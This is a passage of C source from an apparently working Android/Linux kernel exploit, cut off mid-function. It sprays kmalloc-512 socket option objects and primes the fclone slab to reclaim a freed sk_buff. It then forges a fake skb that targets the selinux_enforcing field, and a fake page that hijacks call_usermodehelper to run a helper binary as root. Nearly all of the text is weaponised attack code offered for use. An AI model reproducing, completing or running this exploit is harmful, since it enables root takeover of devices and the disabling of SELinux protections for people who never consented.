#define SPRAY_PER_CPU 8192U
/* Only the stale object's q_cpu needs the primary kmalloc-512 spray. */
#define SPRAY_CPU_COUNT 1U
/* Spray objects held back for the post-gate drain eviction window.  The
 * remaining 8192-post objects are fired on q_cpu immediately BEFORE the
 * post-gate drain to consume any pre-existing free kmalloc-512 slots.  The
 * post objects are split into two chunks fired right after each forward
 * guard-drain chunk, so a discarded stale fclone page is consumed while it
 * is still near the head of q_cpu's order-2 PCP list. */
#define SPRAY_POST_DRAIN_PER_CPU SPRAY_PER_CPU
#define SPRAY_TOTAL (SPRAY_PER_CPU * SPRAY_CPU_COUNT)
/* Keep retired safe-miss spray batches alive for the whole chain: closing
 * them queues tens of thousands of kfree_rcu(txopt) callbacks whose later
 * bulk frees can flood q_cpu PCP and bury the next slot's stale page. */
#define SPRAY_RETIRED_MAX (SPRAY_TOTAL * 32U)
#define SPRAY_OPT_LEN 448U

static int spray_fds[SPRAY_TOTAL];
static int spray_cpus[SPRAY_CPU_COUNT];
static unsigned char spray_ctl[SPRAY_OPT_LEN] __attribute__((aligned(64)));
static int spray_active;
static bool spray_fds_live;
static int *retired_spray_fds;
static size_t retired_spray_count, retired_spray_cap;

/* The old Stage A 4096-socket IPV6_2292PKTOPTIONS drain was removed: it
 * allocated unaccounted kmalloc-2k objects while pipe rings live in
 * kmalloc-cg-4k (GFP_KERNEL_ACCOUNT), and its retained fds accumulated
 * across failed attempts.  Stage A now uses the accounted SCM_RIGHTS
 * scm_fp_list drain defined in race_61821.inc. */

static void spray_close_all(void)
{
	unsigned int i;

	if (spray_fds_live) {
		for (i = 0; i < SPRAY_TOTAL; i++) {
			if (spray_fds[i] >= 0)
				(void)close(spray_fds[i]);
			spray_fds[i] = -1;
		}
		spray_fds_live = false;
	}
	if (retired_spray_fds != NULL) {
		for (i = 0; i < retired_spray_count; i++)
			if (retired_spray_fds[i] >= 0)
				(void)close(retired_spray_fds[i]);
		free(retired_spray_fds);
		retired_spray_fds = NULL;
		retired_spray_count = 0;
		retired_spray_cap = 0;
	}
	spray_active = 0;
}

static void spray_teardown(void)
{
	if (!spray_active)
		return;
	spray_close_all();
}

/* Keep sprayed sockets and their txopt objects alive after a destructive
 * purge: one object was consumed as the fake skb, and closing the whole
 * set would free thousands of kmalloc-512 objects through RCU callbacks
 * during the next stage's reclaim window. */
static void spray_retire(void)
{
	if (!spray_active)
		return;
	spray_active = 0;
}

struct spray_prep_arg {
	int *fds;
	int cpu;
	unsigned int lo;
	unsigned int hi;
	int err;
};

static void *spray_prep_worker(void *opaque)
{
	struct spray_prep_arg *a = opaque;
	unsigned int i;

	if (a->cpu >= 0)
		(void)pin_current_thread(a->cpu);
	for (i = a->lo; i < a->hi; i++) {
		int fd = make_opt_socket();

		if (fd < 0) {
			a->err = errno;
			return NULL;
		}
		a->fds[i] = fd;
	}
	return NULL;
}

static int spray_prepare(const int reclaim_cpus[FULL_RECLAIM_CPU_COUNT])
{
	unsigned int i;
	int err = 0;

	raise_nofile_limit();
	if (spray_active)
		spray_teardown();
	else if (spray_fds_live) {
		/* Retired spray set from an abandoned attempt: remember its
		 * fds so pause_retain() can release them later.  Repeated
		 * misses must not grow this array until the process hits
		 * RLIMIT_NOFILE (old slot-10 logs failed spray_prepare and
		 * quarantined exactly that way); close the oldest retired
		 * batch only when the retained cap is exceeded. */
		if (retired_spray_count + SPRAY_TOTAL > SPRAY_RETIRED_MAX) {
			size_t excess = retired_spray_count + SPRAY_TOTAL -
				SPRAY_RETIRED_MAX;
			size_t drop = excess > retired_spray_count ?
				retired_spray_count : excess;

			for (i = 0; i < drop; i++)
				if (retired_spray_fds[i] >= 0)
					(void)close(retired_spray_fds[i]);
			if (retired_spray_count > drop)
				memmove(retired_spray_fds,
					retired_spray_fds + drop,
					(retired_spray_count - drop) *
					sizeof(*retired_spray_fds));
			retired_spray_count -= drop;
			fprintf(stderr,
				"SPRAY_RETIRED_TRIM closed=%zu kept=%zu max=%u\n",
				drop, retired_spray_count,
				SPRAY_RETIRED_MAX);
		}
		{
			int *grown = realloc(retired_spray_fds,
					     (retired_spray_count + SPRAY_TOTAL) *
					     sizeof(*grown));

			if (grown != NULL) {
				retired_spray_fds = grown;
				for (i = 0; i < SPRAY_TOTAL; i++) {
					if (spray_fds[i] >= 0)
						retired_spray_fds[retired_spray_count++] =
							spray_fds[i];
				}
			} else {
				fprintf(stderr,
					"SPRAY_RETIRED_NOMEM closing=%u retired=%zu\n",
					SPRAY_TOTAL, retired_spray_count);
				for (i = 0; i < SPRAY_TOTAL; i++)
					if (spray_fds[i] >= 0)
						(void)close(spray_fds[i]);
			}
		}
		spray_fds_live = false;
	}
	for (i = 0; i < SPRAY_CPU_COUNT; i++)
		spray_cpus[i] = reclaim_cpus[i];
	for (i = 0; i < SPRAY_TOTAL; i++)
		spray_fds[i] = -1;
	{
		/* 1.93: 8192 个 socket 串行建约 20ms，拆 4 线程（各绑一个
		 * reclaim CPU）并行建，分配语义与原来一致（不 pin 的只是
		 * socket()，真正的 txopt 分配在 fire 时按 spray_cpus 打）。
		 * SPRAY_PREP_SERIAL=1 可回退。 */
		unsigned int nthr = FULL_RECLAIM_CPU_COUNT;

		if (getenv("SPRAY_PREP_SERIAL") != NULL || nthr < 2U ||
		    SPRAY_TOTAL < nthr * 64U) {
			for (i = 0; i < SPRAY_TOTAL; i++) {
				int fd = make_opt_socket();

				if (fd < 0) {
					err = errno;
					break;
				}
				spray_fds[i] = fd;
			}
		} else {
			pthread_t tids[FULL_RECLAIM_CPU_COUNT];
			struct spray_prep_arg args[FULL_RECLAIM_CPU_COUNT];
			unsigned int k;

			for (k = 0; k < nthr; k++) {
				args[k].fds = spray_fds;
				args[k].cpu = reclaim_cpus[k];
				args[k].lo = (unsigned int)((uint64_t)SPRAY_TOTAL *
							    k / nthr);
				args[k].hi = (unsigned int)((uint64_t)SPRAY_TOTAL *
							    (k + 1U) / nthr);
				args[k].err = 0;
				tids[k] = 0;
				if (pthread_create(&tids[k], NULL,
						   spray_prep_worker, &args[k]) != 0) {
					tids[k] = 0;
					spray_prep_worker(&args[k]);
				}
			}
			for (k = 0; k < nthr; k++) {
				if (tids[k] != 0)
					(void)pthread_join(tids[k], NULL);
				if (args[k].err != 0 && err == 0)
					err = args[k].err;
			}
		}
	}
	if (err) {
		spray_active = 1;
		spray_teardown();
		return err;
	}
	spray_active = 1;
	spray_fds_live = true;
	fprintf(stderr, "SPRAY_PREPARED workers=%u\n", SPRAY_TOTAL);
	return 0;
}

static int spray_fire_cpu_range(unsigned int cpu_index,
				unsigned int start, unsigned int end)
{
	unsigned int i;
	int err;

	if (!spray_active || cpu_index >= SPRAY_CPU_COUNT ||
	    start > end || end > SPRAY_PER_CPU)
		return EINVAL;
	if (sched_getcpu() != spray_cpus[cpu_index]) {
		err = pin_current_thread(spray_cpus[cpu_index]);
		if (err != 0)
			return err;
	}
	for (i = start; i < end; i++) {
		unsigned int index = cpu_index * SPRAY_PER_CPU + i;
		int fd = spray_fds[index];

		if (fd < 0)
			return EINVAL;
		err = apply_txopt(fd, spray_ctl);
		if (err != 0) {
			fprintf(stderr,
				"SPRAY_OPT_FAIL cpu=%d index=%u errno=%d\n",
				spray_cpus[cpu_index], index, err);
			return err;
		}
	}
	return 0;
}

static int spray_fire_cpu(unsigned int cpu_index)
{
	return spray_fire_cpu_range(cpu_index, 0U, SPRAY_PER_CPU);
}

static unsigned int spray_post_drain_count(void)
{
	unsigned int post_spray = SPRAY_POST_DRAIN_PER_CPU;
	const char *pe = getenv("SPRAY_PREFIX");

	if (pe != NULL && pe[0] != '\0') {
		unsigned long pv = strtoul(pe, NULL, 0);

		if (pv >= 64UL && pv <= SPRAY_PER_CPU)
			post_spray = (unsigned int)pv;
	}
	return post_spray;
}

static int spray_fire(void)
{
	unsigned int cpu_index;
	int err;

	if (!spray_active)
		return EINVAL;
	for (cpu_index = 0; cpu_index < SPRAY_CPU_COUNT; cpu_index++) {
		err = spray_fire_cpu(cpu_index);
		if (err != 0)
			return err;
	}
	fprintf(stderr, "SPRAY_FIRED workers=%u\n", SPRAY_TOTAL);
	return 0;
}

/* ----------------------------------------------------- fake skb/page build */

#define FAKE_WQ_OFF        0x100UL
#define FAKE_WAIT_OFF      0x200UL
#define FAKE_COMPL_OFF     0x390UL
#define FAKE_PATH_OFF      0x3c0UL
#define FAKE_ARGV_OFF      0x420UL
#define FAKE_ENVP_OFF      0x440UL
#define FAKE_ENVSTR_OFF    0x470UL
#define FAKE_ARG1_OFF      0x500UL
#define FAKE_SOCK_OFF      0x800UL
#define FAKE_ENVSTR        "PATH=/system/bin:/system/xbin:/vendor/bin:/sbin"

static int build_fake_ctl(uint64_t slide, int stage_kind, uint64_t P)
{
	unsigned char *fake;
	size_t txopt_size = (size_t)g_prof.txopt_size;
	size_t fake_off;
	size_t ref_off;
	size_t skb_size;
	uint64_t sk, destructor;

	if (txopt_size == 0U || g_prof.fclones_skb2_off < txopt_size ||
	    g_prof.fclones_ref_off <= g_prof.fclones_skb2_off)
		return EINVAL;
	fake_off = (size_t)g_prof.fclones_skb2_off - txopt_size;
	ref_off = (size_t)g_prof.fclones_ref_off - txopt_size;
	/* sk_buff size is the gap between skb2 and fclone_ref: 248 on
	 * 6.18.21, 240 on 6.6.118.  Every fake field must fit inside. */
	skb_size = (size_t)(g_prof.fclones_ref_off - g_prof.fclones_skb2_off);
	/* First 56 bytes hold the validated cmsg headers; the rest of the
	 * 448-byte option buffer is opaque to the kernel. */
	if (fake_off < 56U || fake_off + skb_size > SPRAY_OPT_LEN ||
	    ref_off + 4U > SPRAY_OPT_LEN ||
	    ref_off < fake_off + skb_size ||
	    g_prof.skb_users_off + 4U > skb_size ||
	    g_prof.skb_head_off + 8U > skb_size ||
	    g_prof.skb_nfct_off + 8U > skb_size ||
	    g_prof.skb_refdst_off + 8U > skb_size ||
	    g_prof.skb_destructor_off + 8U > skb_size ||
	    g_prof.skb_sk_off + 8U > skb_size)
		return EINVAL;
	build_txopt_cmsg(spray_ctl);
	fake = spray_ctl + fake_off;
	put_u64_le(fake, 0x00, 3); /* rb parent_color: root, black, parent 0 */
	put_u64_le(fake, 0x08, 0); /* rb_right */
	put_u64_le(fake, 0x10, 0); /* rb_left */
	if (stage_kind == 0) {
		uint64_t target = g_prof.sym_selinux_state + slide +
				  g_prof.selinux_enforcing_off;

		sk = target - g_prof.sk_rmem_alloc_off;
		destructor = g_prof.sym_sock_rmem_free + slide;
	} else {
		sk = P + FAKE_SOCK_OFF;
		destructor = g_prof.sym_sock_wfree + slide;
	}
	put_u64_le(fake, g_prof.skb_sk_off, sk);
	put_u64_le(fake, g_prof.skb_refdst_off, 0);
	put_u64_le(fake, g_prof.skb_destructor_off, destructor);
	put_u64_le(fake, g_prof.skb_nfct_off, 0);
	fake[g_prof.skb_fclone_byte_off] = 0x08; /* fclone = CLONE (2) */
	fake[g_prof.skb_active_extensions_off] = 0;
	put_u64_le(fake, g_prof.skb_head_off, 0);
	put_u32_le(fake, g_prof.skb_truesize_off, 1);
	put_u32_le(fake, g_prof.skb_users_off, 1);
	put_u32_le(spray_ctl, ref_off, 2);
	return 0;
}

static int build_controlled_page(unsigned char *page, uint64_t slide, uint64_t P,
				 const char *helper_path, const char *marker_path)
{
	size_t wait_func = FAKE_WAIT_OFF + g_prof.wait_func_off;
	size_t wait_entry = FAKE_WAIT_OFF + g_prof.wait_entry_off;
	size_t work = FAKE_WAIT_OFF + g_prof.poll_work_delta;
	size_t sched_byte = FAKE_WAIT_OFF - g_prof.poll_work_sched_back;
	size_t sock = FAKE_SOCK_OFF;
	const char *ug = getenv("UAR_UNLOAD_GUARD");
	const char *ug_norm = NULL;
	const char *kp = getenv("KSU_PACKAGE");
	char env2[64] = "";
	char env3[96] = "";
	size_t env1_sz = sizeof(FAKE_ENVSTR);
	size_t env2_sz = 0;
	size_t env3_sz = 0;

	if (strlen(helper_path) + 1 > FAKE_ARGV_OFF - FAKE_PATH_OFF)
		return ENAMETOOLONG;
	if (strlen(marker_path) + 1 > FAKE_SOCK_OFF - FAKE_ARG1_OFF)
		return ENAMETOOLONG;
	if (ug != NULL && ug[0] != 0) {
		if (strcmp(ug, "1") == 0 || strcmp(ug, "true") == 0 ||
		    strcmp(ug, "yes") == 0)
			ug_norm = "1";
		else if (strcmp(ug, "0") == 0 ||
			 strcmp(ug, "false") == 0 ||
			 strcmp(ug, "no") == 0)
			ug_norm = "0";
	}
	if (ug_norm != NULL) {
		env2_sz = (size_t)snprintf(env2, sizeof(env2),
					   "UAR_UNLOAD_GUARD=%s", ug_norm) + 1U;
		if (env2_sz > sizeof(env2))
			return EINVAL;
	}
	if (kp != NULL && kp[0] != '\0') {
		size_t klen = strlen(kp);

		if (klen > 64)
			return ENAMETOOLONG;
		for (size_t j = 0; j < klen; j++) {
			unsigned char c = (unsigned char)kp[j];

			if (!((c >= 'a' && c <= 'z') ||
			      (c >= 'A' && c <= 'Z') ||
			      (c >= '0' && c <= '9') ||
			      c == '.' || c == '_' || c == '-'))
				return EINVAL;
		}
		env3_sz = (size_t)snprintf(env3, sizeof(env3),
					   "KSU_PACKAGE=%s", kp) + 1U;
		if (env3_sz > sizeof(env3))
			return EINVAL;
	}
	if (env1_sz + env2_sz + env3_sz > FAKE_ARG1_OFF - FAKE_ENVSTR_OFF)
		return EINVAL;
	if (work + g_prof.sub_wait_off + 8U > 4096U ||
	    FAKE_COMPL_OFF + g_prof.completion_task_list_off + 16U > 4096U ||
	    sock + g_prof.sk_write_space_off + 8U > 4096U)
		return EINVAL;
	memset(page, 0, 4096);
	/* socket_wq.wait.head -> entry list node at FAKE_WAIT_OFF+entry_off */
	put_u64_le(page, FAKE_WQ_OFF + g_prof.socket_wq_head_off,
		   P + wait_entry);
	put_u64_le(page, FAKE_WQ_OFF + g_prof.socket_wq_head_off + 8U,
		   P + wait_entry);
	/* wait_queue_entry */
	put_u64_le(page, wait_func, g_prof.sym_aio_poll_wake + slide);
	put_u64_le(page, wait_entry, P + FAKE_WQ_OFF +
		   g_prof.socket_wq_head_off);
	put_u64_le(page, wait_entry + 8U, P + FAKE_WQ_OFF +
		   g_prof.socket_wq_head_off);
	/* poll_iocb.work_scheduled = 0 (memset); subprocess_info at work */
	page[sched_byte] = 0;
	/* queue_work_on() on 6.18 requires the work list node to be
	 * initialized empty (next == prev == &entry); otherwise it WARNs
	 * and drops the work without linking it. */
	put_u64_le(page, work + 8U, P + work + 8U);
	put_u64_le(page, work + 16U, P + work + 8U);
	put_u64_le(page, work + g_prof.work_func_off,
		   g_prof.sym_call_usermodehelper_exec_work + slide);
	put_u64_le(page, work + g_prof.sub_complete_off, P + FAKE_COMPL_OFF);
	put_u64_le(page, work + g_prof.sub_path_off, P + FAKE_PATH_OFF);
	put_u64_le(page, work + g_prof.sub_argv_off, P + FAKE_ARGV_OFF);
	put_u64_le(page, work + g_prof.sub_envp_off, P + FAKE_ENVP_OFF);
	/* completion: done=0, lock=0, task_list self-loop */
	put_u64_le(page, FAKE_COMPL_OFF + g_prof.completion_task_list_off,
		   P + FAKE_COMPL_OFF + g_prof.completion_task_list_off);
	put_u64_le(page, FAKE_COMPL_OFF + g_prof.completion_task_list_off + 8U,
		   P + FAKE_COMPL_OFF + g_prof.completion_task_list_off);
	strcpy((char *)page + FAKE_PATH_OFF, helper_path);
	/* argv = {helper_path, marker_path, NULL} */
	put_u64_le(page, FAKE_ARGV_OFF, P + FAKE_PATH_OFF);
	put_u64_le(page, FAKE_ARGV_OFF + 8, P + FAKE_ARG1_OFF);
	put_u64_le(page, FAKE_ARGV_OFF + 16, 0);
	/* envp = { "PATH=...", ["UAR_UNLOAD_GUARD=0|1"],
	 *          ["KSU_PACKAGE=..."], NULL } */
	{
		size_t ep = FAKE_ENVP_OFF;
		size_t sp = FAKE_ENVSTR_OFF;

		put_u64_le(page, ep, P + sp);
		strcpy((char *)page + sp, FAKE_ENVSTR);
		sp += env1_sz;
		ep += 8U;
		if (env2_sz != 0) {
			put_u64_le(page, ep, P + sp);
			strcpy((char *)page + sp, env2);
			sp += env2_sz;
			ep += 8U;
		}
		if (env3_sz != 0) {
			put_u64_le(page, ep, P + sp);
			strcpy((char *)page + sp, env3);
			sp += env3_sz;
			ep += 8U;
		}
		put_u64_le(page, ep, 0);
	}
	strcpy((char *)page + FAKE_ARG1_OFF, marker_path);
	/* fake struct sock at P+FAKE_SOCK_OFF */
	put_u64_le(page, sock + g_prof.sk_flags_off, 0);
	put_u64_le(page, sock + g_prof.sk_wq_off, P + FAKE_WQ_OFF);
	put_u32_le(page, sock + g_prof.sk_wmem_alloc_off, 2);
	put_u64_le(page, sock + g_prof.sk_write_space_off,
		   g_prof.sym_sock_def_wakeup + slide);
	return 0;
}

/* --------------------------------------- optional external pre-purge check */
/* Diagnostic hook: when VERIFY_DIR is set, pause after the reclaim spray and
 * ask an external root-side verifier (kprobes on tracefs) whether the stale
 * out-of-order rb_node now holds our fake sk_buff.  A verified miss abandons
 * the victim without calling connect(AF_UNSPEC) (which would panic), so
 * reliability experiments can continue without rebooting.  With VERIFY_DIR
 * unset this is a no-op and the normal purge path runs unchanged. */
static int diag_seq;

static int diag_write_atomic(const char *path, const char *text)
{
	char tmp[PATH_MAX + 8];
	int fd;
	size_t len = strlen(text);
	ssize_t wr;

	snprintf(tmp, sizeof(tmp), "%s.tmp", path);
	fd = open(tmp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
	if (fd < 0)
		return -1;
	wr = write(fd, text, len);
	if (wr != (ssize_t)len) {
		close(fd);
		unlink(tmp);
		return -1;
	}
	(void)fsync(fd);
	close(fd);
	return rename(tmp, path);
}

static int diag_wait_file(const char *path, char *buf, size_t size,
			  int timeout_ms)
{
	uint64_t end = monotonic_ns() +
		(uint64_t)timeout_ms * UINT64_C(1000000);

	for (;;) {
		int fd = open(path, O_RDONLY | O_CLOEXEC);

		if (fd >= 0) {
			ssize_t n = read(fd, buf, size - 1);

			close(fd);
			if (n > 0) {
				buf[n] = 0;
				return 0;
			}
		}
		if (monotonic_ns() >= end)
			return -1;
		usleep(2000);
	}
}

static void pause_retain(const char *why);

static bool allow_unverified_purge(void)
{
	const char *e = getenv("ALLOW_UNVERIFIED_PURGE");

	return e != NULL && e[0] != '\0' && atoi(e) != 0;
}

struct slabinfo_stat {
	unsigned long active_objs;
	unsigned long num_objs;
	unsigned long objsize;
	unsigned long objperslab;
	unsigned long pagesperslab;
	unsigned long slabs;
};

/* /proc/slabinfo is readable in the shell/Shizuku domain (uid 2000) but
 * denied to untrusted_app.  SHELL_SLAB_GATE=1 enables the count-level
 * reclaim gate used when the exploit runs as shell without su. */
static bool shell_slab_gate_enabled(void)
{
	const char *e = getenv("SHELL_SLAB_GATE");

	return e != NULL && e[0] != '\0' && atoi(e) != 0;
}

static int slabinfo_read(const char *name, struct slabinfo_stat *out)
{
	FILE *f;
	char line[1024];
	size_t name_len = strlen(name);
	int rc = -1;

	if (out != NULL)
		memset(out, 0, sizeof(*out));
	f = fopen("/proc/slabinfo", "r");
	if (f == NULL)
		return -1;
	while (fgets(line, sizeof(line), f) != NULL) {
		char *slabdata;
		unsigned long active, num, objsize, objperslab, pagesperslab;
		unsigned long active_slabs = 0, num_slabs = 0, shared = 0;

		if (strncmp(line, name, name_len) != 0 ||
		    line[name_len] != ' ')
			continue;
		if (sscanf(line + name_len + 1, "%lu %lu %lu %lu %lu",
			   &active, &num, &objsize, &objperslab,
			   &pagesperslab) != 5)
			continue;
		slabdata = strstr(line, "slabdata");
		if (slabdata != NULL)
			(void)sscanf(slabdata + 9, "%lu %lu %lu",
				     &active_slabs, &num_slabs, &shared);
		if (out != NULL) {
			out->active_objs = active;
			out->num_objs = num;
			out->objsize = objsize;
			out->objperslab = objperslab;
			out->pagesperslab = pagesperslab;
			out->slabs = num_slabs ? num_slabs : active_slabs;
		}
		rc = 0;
		break;
	}
	fclose(f);
	return rc;
}

/* Stage A fclone slab priming: allocate skbuff_fclone_cache objects one at
 * a time on @cpu (each 1-byte TCP send leaves a live receive-clone skb in a
 * held loopback pair) until slabinfo shows that a new slab was allocated.
 * The allocation that creates the slab leaves the CPU's active slab freshly
 * populated (~31 free objects), so the race's Q-lane allocations and any
 * background traffic cannot switch the CPU slab before close(q_fd); the
 * stale object then frees onto the per-CPU freelist and B's immediate send
 * reclaims it exactly.  Returns 1 on success, 0 if slabinfo is unavailable
 * or no slab boundary was observed, -1 on setup/pin failure. */
#define PRIME_SLAB_MAX_PAIRS 64U
#define PRIME_SLAB_MAX_ALLOCS 2048U
static int prime_slab_pairs[PRIME_SLAB_MAX_PAIRS][2];
static unsigned int prime_slab_pair_count;

static int prime_slab_open_pair(void)
{
	struct sockaddr_in local, client;
	socklen_t length = sizeof(local);
	int one = 1;
	int rcvbuf = 4 * 1024 * 1024;
	int sndbuf = 4 * 1024 * 1024;
	int mss = 256;
	int listener, tx, rx;

	if (prime_slab_pair_count >= PRIME_SLAB_MAX_PAIRS)
		return EMFILE;
	memset(&local, 0, sizeof(local));
	local.sin_family = AF_INET;
	local.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	listener = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (listener < 0)
		return errno;
	if (setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    bind(listener, (struct sockaddr *)&local, sizeof(local)) != 0 ||
	    listen(listener, 4) != 0 ||
	    getsockname(listener, (struct sockaddr *)&local, &length) != 0) {
		int err = errno;

		close(listener);
		return err;
	}
	memset(&client, 0, sizeof(client));
	client.sin_family = AF_INET;
	client.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	client.sin_port = local.sin_port;
	tx = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (tx < 0) {
		int err = errno;

		close(listener);
		return err;
	}
	(void)setsockopt(tx, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
	if (setsockopt(tx, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(tx, IPPROTO_TCP, TCP_MAXSEG, &mss, sizeof(mss)) != 0 ||
	    connect(tx, (struct sockaddr *)&client, sizeof(client)) != 0) {
		int err = errno;

		close(tx);
		close(listener);
		return err;
	}
	rx = accept4(listener, NULL, NULL, SOCK_CLOEXEC);
	if (rx < 0) {
		int err = errno;

		close(tx);
		close(listener);
		return err;
	}
	(void)setsockopt(rx, SOL_SOCKET, SO_RCVBUF, &rcvbuf, sizeof(rcvbuf));
	(void)setsockopt(rx, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
	close(listener);
	prime_slab_pairs[prime_slab_pair_count][0] = tx;
	prime_slab_pairs[prime_slab_pair_count][1] = rx;
	prime_slab_pair_count++;
	return 0;
}

static int full_prime_fclone_slab(int cpu)
{
	struct slabinfo_stat before, after;
	const char *e = getenv("PRIME_SLAB");
	unsigned int i;

	if (e != NULL && e[0] != '\0' && atoi(e) == 0)
		return 0;
	if (pin_current_thread(cpu) != 0)
		return -1;
	if (slabinfo_read("skbuff_fclone_cache", &before) != 0)
		return 0;
	if (prime_slab_pair_count == 0 && prime_slab_open_pair() != 0)
		return 0;
	for (i = 0; i < PRIME_SLAB_MAX_ALLOCS; i++) {
		unsigned char payload[512];
		int pair = (int)prime_slab_pair_count - 1;
		int err;

		memset(payload, (int)(i & 0xffU), sizeof(payload));
		err = send_once(prime_slab_pairs[pair][0], payload,
				sizeof(payload));
		if (err != 0) {
			if (prime_slab_open_pair() != 0)
				break;
			if (slabinfo_read("skbuff_fclone_cache", &before) != 0)
				break;
			continue;
		}
		if (slabinfo_read("skbuff_fclone_cache", &after) != 0)
			break;
		if (after.slabs > before.slabs ||
		    after.num_objs > before.num_objs) {
			fprintf(stderr,
				"PRIME_SLAB ok cpu=%d allocs=%u slabs=%lu->%lu objs=%lu->%lu active=%lu->%lu pairs=%u\n",
				cpu, i + 1U, before.slabs, after.slabs,
				before.num_objs, after.num_objs,
				before.active_objs, after.active_objs,
				prime_slab_pair_count);
			return 1;
		}
		before = after;
	}
	fprintf(stderr,
		"PRIME_SLAB miss cpu=%d allocs=%u slabs=%lu objs=%lu active=%lu pairs=%u\n",
		cpu, i, before.slabs, before.num_objs, before.active_objs,
		prime_slab_pair_count);
	return 0;
}

static void prime_slab_release(void)
{
	unsigned int i;

	for (i = 0; i < prime_slab_pair_count; i++) {
		if (prime_slab_pairs[i][0] >= 0)
			(void)close(prime_slab_pairs[i][0]);
		if (prime_slab_pairs[i][1] >= 0)
			(void)close(prime_slab_pairs[i][1]);
		prime_slab_pairs[i][0] = -1;
		prime_slab_pairs[i][1] = -1;
	}
	prime_slab_pair_count = 0;
}

/* Stage B/C populates this from slabinfo after reclaim and before purge:
 * 1 = count gate passed, 0 = miss, -1 = not evaluated. */
static int g_slab_gate_verdict = -1;

static int diag_prepurge(int victim_fd, int stage_kind, unsigned int slot,
			 unsigned int attempt)
{
	const char *dir = getenv("VERIFY_DIR");
	char path[PATH_MAX], msg[256], buf[512];
	int seq;

	/* An unverified purge of a hazardous victim can panic in
	 * rb_next()/skb_rbtree_purge() when the reclaim missed.  Refuse it
	 * unless the operator explicitly opted into the panic risk. */
	if (!dir || !dir[0]) {
		/* Deterministic reclaim + B-decoy safety mode: the purge is
		 * safe by construction (the stale slot is either the fake
		 * kmalloc-512 skb or a live single-node OOO decoy skb), so
		 * no external address-level oracle is required.  The slabinfo
		 * count verdict is diagnostic unless STRICT_SLAB_GATE=1. */
		if (shell_slab_gate_enabled()) {
			const char *strict = getenv("STRICT_SLAB_GATE");
			bool strict_gate = strict != NULL && strict[0] != '\0' &&
				atoi(strict) != 0;

			if (stage_kind == 2) {
				fprintf(stderr,
					"SLABGATE_STAGEA_SKIP slot=%u attempt=%u (no address-level oracle)\n",
					slot, attempt);
				return 1;
			}
			fprintf(stderr,
				"SLABGATE_RESULT slot=%u attempt=%u stage=%d verdict=%s%s\n",
				slot, attempt, stage_kind,
				g_slab_gate_verdict == 1 ? "OK" : "MISS",
				strict_gate ? "" : " (diagnostic)");
			if (strict_gate)
				return g_slab_gate_verdict == 1 ? 1 : 0;
			return 1;
		}
		if (getenv("REQUIRE_VERIFY") != NULL &&
		    atoi(getenv("REQUIRE_VERIFY")) != 0)
			return 2;
		return 1;
	}
	seq = ++diag_seq;
	{
		static const char *const companions[] = {
			"armed_sk", "sk_done", "armed_rd1", "rd1_done",
			"armed_rd2", "rd2_done", "verdict"
		};
		unsigned int ci;

		for (ci = 0; ci < sizeof(companions) / sizeof(companions[0]);
		     ci++) {
			snprintf(path, sizeof(path), "%s/%s.%d", dir,
				 companions[ci], seq);
			(void)unlink(path);
		}
	}
	snprintf(path, sizeof(path), "%s/request.%d", dir, seq);
	snprintf(msg, sizeof(msg), "pid=%d stage=%d slot=%u attempt=%u\n",
		 (int)getpid(), stage_kind, slot, attempt);
	if (diag_write_atomic(path, msg) != 0) {
		fprintf(stderr, "VERIFY_ERR write request errno=%d\n", errno);
		return -2;
	}
	snprintf(path, sizeof(path), "%s/armed_sk.%d", dir, seq);
	if (diag_wait_file(path, buf, sizeof(buf), 8000) != 0) {
		fprintf(stderr, "VERIFY_ERR timeout armed_sk seq=%d\n", seq);
		return -2;
	}
	{
		struct tcp_info info;
		socklen_t len = sizeof(info);

		memset(&info, 0, sizeof(info));
		(void)getsockopt(victim_fd, IPPROTO_TCP, TCP_INFO, &info, &len);
	}
	snprintf(path, sizeof(path), "%s/sk_done.%d", dir, seq);
	(void)diag_write_atomic(path, "1\n");
	snprintf(path, sizeof(path), "%s/armed_rd1.%d", dir, seq);
	if (diag_wait_file(path, buf, sizeof(buf), 8000) != 0) {
		fprintf(stderr, "VERIFY_ERR timeout armed_rd1 seq=%d\n", seq);
		return -2;
	}
	(void)syscall(SYS_getpid);
	snprintf(path, sizeof(path), "%s/rd1_done.%d", dir, seq);
	(void)diag_write_atomic(path, "1\n");
	snprintf(path, sizeof(path), "%s/armed_rd2.%d", dir, seq);
	if (diag_wait_file(path, buf, sizeof(buf), 8000) != 0) {
		fprintf(stderr, "VERIFY_ERR timeout armed_rd2 seq=%d\n", seq);
		return -2;
	}
	(void)syscall(SYS_getpid);
	snprintf(path, sizeof(path), "%s/rd2_done.%d", dir, seq);
	(void)diag_write_atomic(path, "1\n");
	snprintf(path, sizeof(path), "%s/verdict.%d", dir, seq);
	if (diag_wait_file(path, buf, sizeof(buf), 8000) != 0) {
		fprintf(stderr, "VERIFY_ERR timeout verdict seq=%d\n", seq);
		return -2;
	}
	fprintf(stderr, "VERIFY_RESULT seq=%d stage=%d slot=%u attempt=%u %s",
		seq, stage_kind, slot, attempt, buf);
	if (buf[0] == 'O' && buf[1] == 'K') {
		if (getenv("VERIFY_DRY"))
			return 0;
		return 1;
	}
	if (strncmp(buf, "ERR", 3) == 0)
		return -2;
	return 0;
}

/* Non-reclaim CPU chosen for guard/decoy closure after a Stage B/C purge.
 * Freeing thousands of fclone skbs on a reclaim CPU right before the next
 * stage's order-2 PCP reclaim can push the target slab page to buddy and
 * make the Stage C purge walk a freed object. */
static int g_stage_cleanup_cpu = -1;

static int full_pick_cleanup_cpu(int old_cpu, int morph_cpu, int v_cpu,
				 int q_cpu)
{
	int c;

	for (c = 0; c < 8; c++) {
		if (c == old_cpu || c == morph_cpu || c == v_cpu || c == q_cpu)
			continue;
		if (g_decoy_allowed_cpus_valid &&
		    !CPU_ISSET(c, &g_decoy_allowed_cpus))
			continue;
		if (!cpu_usable2(c))
			continue;
		return c;
	}
	return -1;
}

static void close_stage_guards(struct full_exploit_stage *stage)
{
	unsigned int i;

	if (g_stage_cleanup_cpu >= 0)
